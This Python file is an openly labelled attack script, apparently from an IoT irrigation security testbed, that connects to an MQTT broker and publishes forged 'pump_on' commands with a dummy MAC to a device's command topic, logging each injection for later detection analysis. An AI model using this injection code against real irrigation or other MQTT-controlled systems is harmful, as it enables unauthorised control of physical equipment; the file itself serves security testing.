"""Attack script: Unauthorised Command.

Injects forged pump activation commands on irrigation/<dev>/cmd.
"""

import argparse
import json
import logging
import os
import sys
import time

BASE = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
if BASE not in sys.path:
    sys.path.insert(0, BASE)

try:
    import paho.mqtt.client as mqtt
except ImportError:
    mqtt = None

from central.cfg import cfg
from central import storage

logging.basicConfig(level=logging.INFO, format="[%(asctime)s] [UNAUTH_COMMAND_ATTACK] %(message)s")
logger = logging.getLogger("attack.unauth_cmd")


def main():
    parser = argparse.ArgumentParser(description="Attack: Publish unauthorised pump commands")
    parser.add_argument("--dev", default="dev-001", help="Target device")
    parser.add_argument("--count", type=int, default=1, help="Number of rogue commands")
    parser.add_argument("--host", default="localhost", help="Broker host")
    parser.add_argument("--port", type=int, default=1883, help="Broker port")
    args = parser.parse_args()

    if mqtt is None:
        logger.error("paho-mqtt required")
        return

    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="rogue_commander")
    try:
        client.connect(args.host, args.port, keepalive=30)
        client.loop_start()

        for i in range(args.count):
            now = time.time()
            forged_cmd = {
                "v": 1,
                "dev": args.dev,
                "cid": 9999 + i,
                "ts": int(now),
                "cmd": "pump_on",
                "dur": 5,
                "mac": "deadbeef" * 8
            }
            topic = f"irrigation/{args.dev}/cmd"
            client.publish(topic, json.dumps(forged_cmd), qos=1)
            storage.insert_injection(now, "UNAUTHORISED_COMMAND", {"dev": args.dev, "cid": 9999 + i})
            logger.info("Published unauthorised command to %s at %f", topic, now)
            time.sleep(1)

    finally:
        time.sleep(1)
        client.loop_stop()
        client.disconnect()


if __name__ == "__main__":
    main()
